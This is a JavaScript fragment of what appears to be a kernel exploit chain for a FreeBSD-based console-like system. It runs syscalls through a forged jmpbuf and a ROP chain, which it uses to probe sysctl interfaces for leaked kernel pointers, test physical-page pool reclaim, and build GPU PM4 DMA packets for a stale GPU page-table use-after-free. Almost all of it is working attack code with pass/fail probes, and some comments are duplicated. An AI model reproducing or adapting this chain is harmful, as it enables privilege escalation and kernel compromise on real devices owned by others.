    probePost('tcp-read', `rv=0x${hex32(tpRdH)}${hex32(tpRdL)}|len=0x${hex32(tpLen)}|kptrs=0x${hex32(tpKp)}|raw=${tpRaw || 'zero'}|sample=${tpSample || '-'}`);
    if (tpRdL === 0 && tpRdH === 0 && tpKp > 0) verdict('TCPPCB_LEAK_OK|kptrs=0x' + hex32(tpKp) + '|len=0x' + hex32(tpLen) + '|sample=' + tpSample, 'pass');
    else verdict('TCPPCB_NONE|rv=0x' + hex32(tpRdH) + hex32(tpRdL) + '|len=0x' + hex32(tpLen) + '|kptrs=0x' + hex32(tpKp), 'fail');
    return;

    // Probe kern.devstat.all via sysctl name2oid: sysctl_devstat copies raw
    // Probe kern.devstat.all via sysctl name2oid: sysctl_devstat copies raw
    // struct devstat records (dev_links/id kernel pointers) directly to userland.
    const DS_BUF = 0x10000;
    const DS_CAP = 0x0e000;
    const DS_MIB = 0x1e800;
    const DS_OID = 0x1e900;
    const DS_LEN = 0x1e980;
    const DS_NAME = 0x1ea00;
    const ds_name = 'kern.devstat.all';
    for (let i = 0; i < ds_name.length; i++) stage_raw[DS_NAME + i] = ds_name.charCodeAt(i);
    stage_raw[DS_NAME + ds_name.length] = 0;
    stage_write32(stage_view, DS_MIB + 0x00, 0);
    stage_write32(stage_view, DS_MIB + 0x04, 3);
    stage_write64(stage_view, DS_LEN, 0x80);
    for (let i = 0; i < 0x80; i += 8) stage_write64(stage_view, DS_OID + i, 0);
    p12_frame(202, stage.backing + DS_MIB, 2, stage.backing + DS_OID, stage.backing + DS_LEN, stage.backing + DS_NAME, ds_name.length);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('devstat-name2oid'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const dsN2L = stage_view.getUint32(RESULT_OFF, true), dsN2H = stage_view.getUint32(RESULT_OFF + 4, true);
    const dsOidLen = stage_view.getUint32(DS_LEN, true);
    probePost('devstat-name2oid', `rv=0x${hex32(dsN2H)}${hex32(dsN2L)}|len=0x${hex32(dsOidLen)}`);
    if (dsN2L !== 0 || dsN2H !== 0 || dsOidLen < 8 || (dsOidLen & 3) !== 0) {
      verdict('DEVSTAT_NAME2OID_FAIL|rv=0x' + hex32(dsN2H) + hex32(dsN2L) + '|len=0x' + hex32(dsOidLen), 'fail');
      return;
    }
    const dsMibCnt = dsOidLen / 4;
    stage_write64(stage_view, DS_LEN, DS_CAP);
    for (let i = 0; i < 0x100; i += 8) stage_write64(stage_view, DS_BUF + i, 0);
    p12_frame(202, stage.backing + DS_OID, dsMibCnt, stage.backing + DS_BUF, stage.backing + DS_LEN, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('devstat-read'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const dsRdL = stage_view.getUint32(RESULT_OFF, true), dsRdH = stage_view.getUint32(RESULT_OFF + 4, true);
    const dsLen = stage_view.getUint32(DS_LEN, true);
    let dsKp = 0, dsRaw = '', dsSample = '';
    if (dsRdL === 0 && dsRdH === 0) {
      const max = Math.min(dsLen, DS_CAP);
      for (let i = 0; i + 8 <= max; i += 8) {
        const lo = stage_view.getUint32(DS_BUF + i, true);
        const hi = stage_view.getUint32(DS_BUF + i + 4, true);
        if ((hi !== 0 || lo !== 0) && !dsRaw) dsRaw = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
        if (hi >= 0xffff8000) {
          dsKp++;
          if (!dsSample) dsSample = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
        }
      }
    }
    probePost('devstat-read', `rv=0x${hex32(dsRdH)}${hex32(dsRdL)}|len=0x${hex32(dsLen)}|kptrs=0x${hex32(dsKp)}|raw=${dsRaw || 'zero'}|sample=${dsSample || '-'}`);
    if (dsRdL === 0 && dsRdH === 0 && dsKp > 0) verdict('DEVSTAT_LEAK_OK|kptrs=0x' + hex32(dsKp) + '|len=0x' + hex32(dsLen) + '|sample=' + dsSample, 'pass');
    else verdict('DEVSTAT_LEAK_NONE|rv=0x' + hex32(dsRdH) + hex32(dsRdL) + '|len=0x' + hex32(dsLen) + '|kptrs=0x' + hex32(dsKp), 'fail');
    return;

    // Pool-10 candidate test: map anonymous pages with candidate flags, mark them,
    // Pool-10 candidate test: map anonymous pages with candidate flags, mark them,
    // free them via munmap, and immediately grow a physhm object (domain 0, DEFAULT pool).
    // A domain-0 page is reclaimed and its marker appears in the physhm mapping; a
    // pool-10 page is not reclaimed and its marker is absent.
    const POOL_CHAIN_OFF = 0x18000;
    const pool_map_flags = [
      { name: 'ctrl', flags: 0x1002 },
      { name: 'f8000', flags: 0x9002 },
      { name: 'f80000', flags: 0x81002 },
      { name: 'f400', flags: 0x402 },
    ];
    const pool_vas = [0, 0, 0, 0];
    p12_frame(477, 0, 0x4000, 3, pool_map_flags[0].flags, 0xffffffffffffffffn, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('poold-mmap0'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    { const l = stage_view.getUint32(RESULT_OFF, true), h = stage_view.getUint32(RESULT_OFF + 4, true);
      probePost('poold-mmap0', `name=ctrl|res=0x${hex32(h)}${hex32(l)}`);
      if (!(l === 0xffffffff && h === 0xffffffff)) pool_vas[0] = l + h * 4294967296; }

    p12_frame(477, 0, 0x4000, 3, pool_map_flags[1].flags, 0xffffffffffffffffn, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('poold-mmap1'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    { const l = stage_view.getUint32(RESULT_OFF, true), h = stage_view.getUint32(RESULT_OFF + 4, true);
      probePost('poold-mmap1', `name=f8000|res=0x${hex32(h)}${hex32(l)}`);
      if (!(l === 0xffffffff && h === 0xffffffff)) pool_vas[1] = l + h * 4294967296; }

    p12_frame(477, 0, 0x4000, 3, pool_map_flags[2].flags, 0xffffffffffffffffn, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('poold-mmap2'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    { const l = stage_view.getUint32(RESULT_OFF, true), h = stage_view.getUint32(RESULT_OFF + 4, true);
      probePost('poold-mmap2', `name=f80000|res=0x${hex32(h)}${hex32(l)}`);
      if (!(l === 0xffffffff && h === 0xffffffff)) pool_vas[2] = l + h * 4294967296; }

    p12_frame(477, 0, 0x4000, 3, pool_map_flags[3].flags, 0xffffffffffffffffn, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('poold-mmap3'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    { const l = stage_view.getUint32(RESULT_OFF, true), h = stage_view.getUint32(RESULT_OFF + 4, true);
      probePost('poold-mmap3', `name=f400|res=0x${hex32(h)}${hex32(l)}`);
      if (!(l === 0xffffffff && h === 0xffffffff)) pool_vas[3] = l + h * 4294967296; }

    p12_frame(629, 1, 2, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('poold-physhm-open'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const poolPfL = stage_view.getUint32(RESULT_OFF, true), poolPfH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('poold-physhm-open', `res=0x${hex32(poolPfH)}${hex32(poolPfL)}`);
    if (poolPfH !== 0 || poolPfL >= 0x80000000) { verdict('POOL10_PHYSHM_OPEN_FAIL|res=0x' + hex32(poolPfH) + hex32(poolPfL), 'fail'); return; }
    const pool_pfd = poolPfL;

    const pool_cands = [];
    for (let idx = 0; idx < 4; idx++) {
      const name = pool_map_flags[idx].name;
      const va = pool_vas[idx];
      if (!va) continue;
      const from = 0x1100 + idx, to = 0x2200 + idx;
      try {
        fr_sync_write_pair(va % 4294967296, Math.floor(va / 4294967296), from, to, 'POOLMARK_' + name);
      } catch (e) {
        probePost('poold-marker', `${name}|write_err`);
        continue;
      }
      const b = read_memory(va, 8, 'POOLMARK_' + name);
      const lo = (b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0;
      const hi = (b[4] | (b[5] << 8) | (b[6] << 16) | (b[7] << 24)) >>> 0;
      if (lo !== from || hi !== to) {
        probePost('poold-marker', `${name}|mismatch=0x${hex32(hi)}${hex32(lo)}`);
        continue;
      }
      pool_cands.push({ name, va, from, to });
      probePost('poold-marker', `${name}|ok|va=0x${hex64(va)}`);
    }
    const pool_ctrl = pool_cands.find((c) => c.name === 'ctrl');
    if (!pool_ctrl) { verdict('POOL10_CTRL_INVALID', 'fail'); return; }

    let poolPos = POOL_CHAIN_OFF;
    const poolPush = (v) => { stage_write64(stage_view, poolPos, v); poolPos += 8; };
    for (let j = 0; j < pool_cands.length; j++) {
      const c = pool_cands[j];
      poolPush(targets.pop_rax); poolPush(73);
      poolPush(targets.pop_rdi); poolPush(c.va);
      poolPush(targets.pop_rsi); poolPush(0x4000);
      poolPush(trampoline);
      poolPush(targets.pop_rax); poolPush(480);
      poolPush(targets.pop_rdi); poolPush(pool_pfd);
      poolPush(targets.pop_rsi); poolPush((j + 1) * 0x4000);
      poolPush(trampoline);
    }
    poolPush(targets.pop_rdi); poolPush(stage.backing + JMPBUF_ORIG);
    poolPush(targets.ret); poolPush(targets.longjmp_fn);
    if (poolPos > 0x1f000) { verdict('POOL10_CHAIN_OVERFLOW', 'fail'); return; }

    forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + POOL_CHAIN_OFF);
    pack_callback_graph_stage(STAGE_GRAPH, graph_base, arw_handoff.packed_properties, module, callable);
    stage_write64(stage_view, STAGE_K, targets.ap);
    stage_write64(stage_view, STAGE_K + 8, stage.backing + JMPBUF_ROP);
    stage_write64(stage_view, STAGE_K + 16, targets.longjmp_fn);
    skipPackOnce = true;
    phaseQuiet = true;
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    phaseQuiet = false;
    probePost('poold-batch', `n=0x${hex32(pool_cands.length)}`);

    p12_frame(477, 0, pool_cands.length * 0x4000, 0x33, 1, pool_pfd, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('poold-physhm-map'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const poolPmL = stage_view.getUint32(RESULT_OFF, true), poolPmH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('poold-physhm-map', `res=0x${hex32(poolPmH)}${hex32(poolPmL)}`);
    if (poolPmH === 0xffffffff && poolPmL === 0xffffffff) { verdict('POOL10_PHYSHM_MAP_FAIL', 'fail'); return; }
    const pool_pva = poolPmL + poolPmH * 4294967296;

    const pool_results = [];
    for (let j = 0; j < pool_cands.length; j++) {
      const c = pool_cands[j];
      const b = read_memory(pool_pva + j * 0x4000, 8, 'POOLPHY_' + c.name);
      const lo = (b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0;
      const hi = (b[4] | (b[5] << 8) | (b[6] << 16) | (b[7] << 24)) >>> 0;
      const hit = lo === c.from && hi === c.to;
      pool_results.push(`${c.name}=${hit ? 'P' : 'N'}`);
    }
    const pool_str = pool_results.join('|');
    const ctrl_res = pool_results.find((s) => s.startsWith('ctrl=')) || 'ctrl=X';
    const pool_hit10 = pool_results.some((s) => !s.startsWith('ctrl=') && s.endsWith('=N'));
    if (ctrl_res === 'ctrl=P' && pool_hit10) verdict('POOL10_PATH_OK|' + pool_str, 'pass');
    else verdict('POOL10_TEST|' + pool_str, 'fail');
    return;

    // Fast sysctl info-leak probe (correct RCX arg4): KERN_FILE / KERN_PROC_FILEDESC / KERN_PROC_KSTACK.
    const SC_BUF = 0x10000;
    const SC_CAP = 0x2000;
    const SC_MIB = 0x12e00;
    const SC_LEN = 0x12e20;
    const sc_clear = (off, len) => {
      for (let i = 0; i < len; i += 8) stage_write64(stage_view, off + i, 0);
    };
    const sc_scan = (off, len, label) => {
      const max = Math.min(len, SC_CAP);
      let kp = 0, raw = '', sample = '';
      for (let i = 0; i + 8 <= max; i += 8) {
        const lo = stage_view.getUint32(off + i, true);
        const hi = stage_view.getUint32(off + i + 4, true);
        if ((hi !== 0 || lo !== 0) && !raw) raw = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
        if (hi >= 0xffff8000) {
          kp++;
          if (!sample) sample = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
        }
      }
      probePost(label, `len=0x${hex32(len)}|kptrs=0x${hex32(kp)}|raw=${raw || 'zero'}|sample=${sample || '-'}`);
      return kp;
    };
    let sc_any = 0;

    stage_write32(stage_view, SC_MIB + 0x00, 1);
    stage_write32(stage_view, SC_MIB + 0x04, 15); // {CTL_KERN, KERN_FILE}
    stage_write64(stage_view, SC_LEN, SC_CAP);
    sc_clear(SC_BUF, 0x1000);
    p12_frame(202, stage.backing + SC_MIB, 2, stage.backing + SC_BUF, stage.backing + SC_LEN, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('sysctl-kernfile');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const sc1Lo = stage_view.getUint32(RESULT_OFF, true), sc1Hi = stage_view.getUint32(RESULT_OFF + 4, true);
    const sc1Len = stage_view.getUint32(SC_LEN, true);
    if (sc1Lo === 0 && sc1Hi === 0) sc_any += sc_scan(SC_BUF, sc1Len, 'sysctl-kernfile');
    else probePost('sysctl-kernfile', `rv=0x${hex32(sc1Hi)}${hex32(sc1Lo)}`);

    p12_frame(20, 0, 0, 0, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('sysctl-getpid');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const scPidLo = stage_view.getUint32(RESULT_OFF, true), scPidHi = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('sysctl-getpid', `pid=0x${hex32(scPidLo)}|hi=0x${hex32(scPidHi)}`);

    stage_write32(stage_view, SC_MIB + 0x00, 1);
    stage_write32(stage_view, SC_MIB + 0x04, 14);
    stage_write32(stage_view, SC_MIB + 0x08, 33); // KERN_PROC_FILEDESC
    stage_write32(stage_view, SC_MIB + 0x0C, scPidLo);
    stage_write64(stage_view, SC_LEN, SC_CAP);
    sc_clear(SC_BUF, 0x1000);
    p12_frame(202, stage.backing + SC_MIB, 4, stage.backing + SC_BUF, stage.backing + SC_LEN, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('sysctl-filedesc');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const sc2Lo = stage_view.getUint32(RESULT_OFF, true), sc2Hi = stage_view.getUint32(RESULT_OFF + 4, true);
    const sc2Len = stage_view.getUint32(SC_LEN, true);
    if (sc2Lo === 0 && sc2Hi === 0) sc_any += sc_scan(SC_BUF, sc2Len, 'sysctl-filedesc');
    else probePost('sysctl-filedesc', `rv=0x${hex32(sc2Hi)}${hex32(sc2Lo)}`);

    stage_write32(stage_view, SC_MIB + 0x00, 1);
    stage_write32(stage_view, SC_MIB + 0x04, 14);
    stage_write32(stage_view, SC_MIB + 0x08, 15); // KERN_PROC_KSTACK
    stage_write32(stage_view, SC_MIB + 0x0C, scPidLo);
    stage_write64(stage_view, SC_LEN, SC_CAP);
    sc_clear(SC_BUF, 0x1000);
    p12_frame(202, stage.backing + SC_MIB, 4, stage.backing + SC_BUF, stage.backing + SC_LEN, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('sysctl-kstack');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const sc3Lo = stage_view.getUint32(RESULT_OFF, true), sc3Hi = stage_view.getUint32(RESULT_OFF + 4, true);
    const sc3Len = stage_view.getUint32(SC_LEN, true);
    if (sc3Lo === 0 && sc3Hi === 0) sc_any += sc_scan(SC_BUF, sc3Len, 'sysctl-kstack');
    else probePost('sysctl-kstack', `rv=0x${hex32(sc3Hi)}${hex32(sc3Lo)}`);

    if (sc_any > 0) {
      verdict(`SYSCTL_LEAK_OK|kptrs=0x${hex32(sc_any)}`, 'pass');
      return;
    }
    verdict('SYSCTL_LEAK_NONE|kernfile=0x' + hex32(sc1Lo) + '|filedesc=0x' + hex32(sc2Lo) + '|kstack=0x' + hex32(sc3Lo), 'fail');
    return;

}

    // [1] shm_open(SHM_ANON=1, O_RDWR|O_CREAT=0x202, mode=0777)
    p12_frame(482, 1, 0x202, 0x1ff);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12-shm-open');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12ShLo = stage_view.getUint32(RESULT_OFF, true);
    const p12ShHi = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12-shm-open', `res=0x${hex32(p12ShHi)}${hex32(p12ShLo)}`);
    if (p12ShHi !== 0 || p12ShLo >= 0x80000000) {
      verdict('P12_SHM_OPEN_FAIL|res=0x' + hex32(p12ShHi) + hex32(p12ShLo), 'fail');
      return;
    }
    const p12_shm_fd = p12ShLo;

    // [2] ftruncate(fd, 0x10000)
    p12_frame(480, p12_shm_fd, 0x10000, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12-ftruncate');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12FtLo = stage_view.getUint32(RESULT_OFF, true);
    const p12FtHi = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12-ftruncate', `res=0x${hex32(p12FtHi)}${hex32(p12FtLo)}|fd=0x${hex32(p12_shm_fd)}`);
    if (p12FtLo !== 0 || p12FtHi !== 0) {
      verdict('P12_FTRUNCATE_FAIL|res=0x' + hex32(p12FtHi) + hex32(p12FtLo), 'fail');
      return;
    }

    // [3] mmap(0, 0x10000, PROT_READ|PROT_GPU_READ=0x11, MAP_PRIVATE=0x2, fd, 0)
    p12_frame(477, 0, 0x10000, 0x11, 0x2, p12_shm_fd, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12-mmap');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12MmL = stage_view.getUint32(RESULT_OFF, true);
    const p12MmH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12-mmap', `res=0x${hex32(p12MmH)}${hex32(p12MmL)}|fd=0x${hex32(p12_shm_fd)}`);
    if (p12MmH === 0xffffffff && p12MmL === 0xffffffff) {
      verdict('P12_MMAP_FAIL', 'fail');
      return;
    }
    const p12_va = p12MmL + p12MmH * 4294967296;

    // [4] mlock(va, 0x10000)
    p12_frame(203, p12_va, 0x10000, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12-mlock');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12MlL = stage_view.getUint32(RESULT_OFF, true);
    const p12MlH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12-mlock', `res=0x${hex32(p12MlH)}${hex32(p12MlL)}|va=0x${hex64(p12_va)}`);
    if (p12MlL !== 0 || p12MlH !== 0) {
      verdict('P12_MLOCK_FAIL|res=0x' + hex32(p12MlH) + hex32(p12MlL), 'fail');
      return;
    }

    // [5] mprotect(va, 0x10000, PROT_READ|PROT_WRITE|PROT_GPU_READ=0x13)
    p12_frame(74, p12_va, 0x10000, 0x13);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12-mprotect');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12MpL = stage_view.getUint32(RESULT_OFF, true);
    const p12MpH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12-mprotect', `res=0x${hex32(p12MpH)}${hex32(p12MpL)}|va=0x${hex64(p12_va)}`);
    if (p12MpL !== 0 || p12MpH !== 0) {
      verdict('P12_MPROTECT_FAIL|res=0x' + hex32(p12MpH) + hex32(p12MpL), 'fail');
      return;
    }

    // [6] open("/dev/gc", O_RDWR=2)
    p12_frame(5, stage.backing + P12_PATH_OFF, 2, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12-gc-open');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12GcL = stage_view.getUint32(RESULT_OFF, true);
    const p12GcH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12-gc-open', `res=0x${hex32(p12GcH)}${hex32(p12GcL)}`);
    if (p12GcH !== 0 || p12GcL >= 0x80000000) {
      verdict('P12_GC_OPEN_FAIL|res=0x' + hex32(p12GcH) + hex32(p12GcL), 'fail');
      return;
    }

    // [7] Map one GPU-visible shm page over a free stage page (MAP_FIXED,
    //     MAP_SHARED, PROT_RW|PROT_GPU_READ|PROT_GPU_WRITE=0x33).  The
    //     command/IBD/submit block and the readback buffer share this page so
    //     a second aligned page remains free for physhm reclaim.
    const p12_map_off = 0x14000 + ((0x4000 - (stage.backing % 0x4000)) % 0x4000);
    const p12_map_addr = stage.backing + p12_map_off;
    if ((p12_map_addr % 0x4000) !== 0 || p12_map_off + 0x4000 > 0x20000) throw new Error('P12_MAP_ALIGN');
    p12_frame(477, p12_map_addr, 0x4000, 0x33, 0x11, p12_shm_fd, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12-gpu-map');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12GmL = stage_view.getUint32(RESULT_OFF, true);
    const p12GmH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12-gpu-map', `res=0x${hex32(p12GmH)}${hex32(p12GmL)}|want=0x${hex64(p12_map_addr)}|off=0x${hex32(p12_map_off)}`);
    if (p12GmH === 0xffffffff && p12GmL === 0xffffffff) {
      verdict('P12_GPU_MAP_FAIL', 'fail');
      return;
    }
    if (p12GmH !== Math.floor(p12_map_addr / 4294967296) || p12GmL !== (p12_map_addr % 4294967296)) {
      verdict('P12_GPU_MAP_NOT_FIXED|res=0x' + hex32(p12GmH) + hex32(p12GmL), 'fail');
      return;
    }

    // [8] Build a PM4 DMA_DATA copy packet: src -> dst inside GPU shm page.
    const p12_cmd_off = p12_map_off;
    const p12_ibd_off = p12_map_off + 0x80;
    const p12_sub_off = p12_map_off + 0x100;
    const p12_ts_off = p12_map_off + 0x140;
    let p12WaitNs = 100000000;
    const p12_data_off = p12_map_off + 0x1000;
    const p12_src_off = p12_data_off;
    const p12_dst_off = p12_data_off + 0x200;
    const p12_cmd_va = stage.backing + p12_cmd_off;
    const p12_ibd_va = stage.backing + p12_ibd_off;
    const p12_sub_va = stage.backing + p12_sub_off;
    const p12_src_va = stage.backing + p12_src_off;
    const p12_dst_va = stage.backing + p12_dst_off;
    stage_view.setUint32(p12_src_off, 0x11223344, true);
    stage_view.setUint32(p12_src_off + 4, 0x55667788, true);
    stage_view.setUint32(p12_dst_off, 0, true);
    stage_view.setUint32(p12_dst_off + 4, 0, true);
    // PM4 DMA_DATA COPY: header, ATTR 0x8C00C000, src lo/hi, dst lo/hi, len
    stage_view.setUint32(p12_cmd_off + 0x00, 0xC0055000, true);
    stage_view.setUint32(p12_cmd_off + 0x04, 0x8C00C000, true);
    stage_view.setUint32(p12_cmd_off + 0x08, p12_src_va % 4294967296, true);
    stage_view.setUint32(p12_cmd_off + 0x0C, Math.floor(p12_src_va / 4294967296), true);
    stage_view.setUint32(p12_cmd_off + 0x10, p12_dst_va % 4294967296, true);
    stage_view.setUint32(p12_cmd_off + 0x14, Math.floor(p12_dst_va / 4294967296), true);
    stage_view.setUint32(p12_cmd_off + 0x18, 8, true);
    // IB descriptor (16B): IT_INDIRECT_BUFFER header, addr lo/hi, dwords.
    stage_view.setUint32(p12_ibd_off + 0x00, 0xC0023F00, true);
    stage_view.setUint32(p12_ibd_off + 0x04, p12_cmd_va % 4294967296, true);
    stage_view.setUint32(p12_ibd_off + 0x08, Math.floor(p12_cmd_va / 4294967296), true);
    stage_view.setUint32(p12_ibd_off + 0x0C, 7, true);
    // Submit struct {queue_type=0, num_cbs=1, ibd_va}
    stage_view.setUint32(p12_sub_off + 0x00, 0, true);
    stage_view.setUint32(p12_sub_off + 0x04, 1, true);
    stage_view.setUint32(p12_sub_off + 0x08, p12_ibd_va % 4294967296, true);
    stage_view.setUint32(p12_sub_off + 0x0C, Math.floor(p12_ibd_va / 4294967296), true);
    // timespec for 100ms nanosleep
    stage_write64(stage_view, p12_ts_off, 0);
    stage_write64(stage_view, p12_ts_off + 8, 100000000);

    p12_frame(54, p12GcL, 0xC0108102, p12_sub_va, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12-gpu-submit');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12IoL = stage_view.getUint32(RESULT_OFF, true);
    const p12IoH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12-gpu-submit', `res=0x${hex32(p12IoH)}${hex32(p12IoL)}|gc=0x${hex32(p12GcL)}`);

    p12_frame(240, stage.backing + p12_ts_off, 0, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12-gpu-wait');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12NsL = stage_view.getUint32(RESULT_OFF, true);
    const p12NsH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12-gpu-wait', `res=0x${hex32(p12NsH)}${hex32(p12NsL)}`);

    const p12D0 = stage_view.getUint32(p12_dst_off, true);
    const p12D1 = stage_view.getUint32(p12_dst_off + 4, true);
    if (p12D0 !== 0x11223344 || p12D1 !== 0x55667788) {
      verdict('P12_GPU_DMA_MISMATCH|got=0x' + hex32(p12D1) + hex32(p12D0) + '|io=0x' + hex32(p12IoH) + hex32(p12IoL), 'fail');
      return;
    }
    probePost('p12-gpu-dma-ok', `gc=0x${hex32(p12GcL)}|va=0x${hex64(p12_map_addr)}|data=0x${hex32(p12D1)}${hex32(p12D0)}`);

    // [9] Stale GPU PTE test: separate victim shm, warm GPU PTE, mlock,
    //     COW mprotect, ftruncate(0)+close to free old pages, reclaim with
    //     physhm, write marker via stage_view, then GPU-read P again.
    const p12_write_copy_cmd = (src_va, dst_va, len) => {
      stage_view.setUint32(p12_cmd_off + 0x00, 0xC0055000, true);
      stage_view.setUint32(p12_cmd_off + 0x04, 0x8C00C000, true);
      stage_view.setUint32(p12_cmd_off + 0x08, src_va % 4294967296, true);
      stage_view.setUint32(p12_cmd_off + 0x0C, Math.floor(src_va / 4294967296), true);
      stage_view.setUint32(p12_cmd_off + 0x10, dst_va % 4294967296, true);
      stage_view.setUint32(p12_cmd_off + 0x14, Math.floor(dst_va / 4294967296), true);
      stage_view.setUint32(p12_cmd_off + 0x18, len, true);
      stage_view.setUint32(p12_ibd_off + 0x00, 0xC0023F00, true);
      stage_view.setUint32(p12_ibd_off + 0x04, p12_cmd_va % 4294967296, true);
      stage_view.setUint32(p12_ibd_off + 0x08, Math.floor(p12_cmd_va / 4294967296), true);
      stage_view.setUint32(p12_ibd_off + 0x0C, 7, true);
      stage_view.setUint32(p12_sub_off + 0x00, 0, true);
      stage_view.setUint32(p12_sub_off + 0x04, 1, true);
      stage_view.setUint32(p12_sub_off + 0x08, p12_ibd_va % 4294967296, true);
      stage_view.setUint32(p12_sub_off + 0x0C, Math.floor(p12_ibd_va / 4294967296), true);
    };

    const p12_setup_gpu_copy = (src_va, len) => {
      p12_write_copy_cmd(src_va, p12_dst_va, len);
      p12_frame(54, p12GcL, 0xC0108102, p12_sub_va, 0);
      seed_result(RESULT_OFF);
      seed_result(SIGFAIL_OFF);
      setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    };
    const p12_setup_wait = () => {
      // Rewrite timespec every call so stage/module-list overlap can never
      // corrupt the wait duration on non-0x14000 alignments.
      stage_write64(stage_view, p12_ts_off, 0);
      stage_write64(stage_view, p12_ts_off + 8, p12WaitNs);
      p12_frame(240, stage.backing + p12_ts_off, 0, 0);
      seed_result(RESULT_OFF);
      seed_result(SIGFAIL_OFF);
      setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    };

    // open fresh victim shm
    // open fresh victim shm
    p12_frame(482, 1, 0x202, 0x1ff);
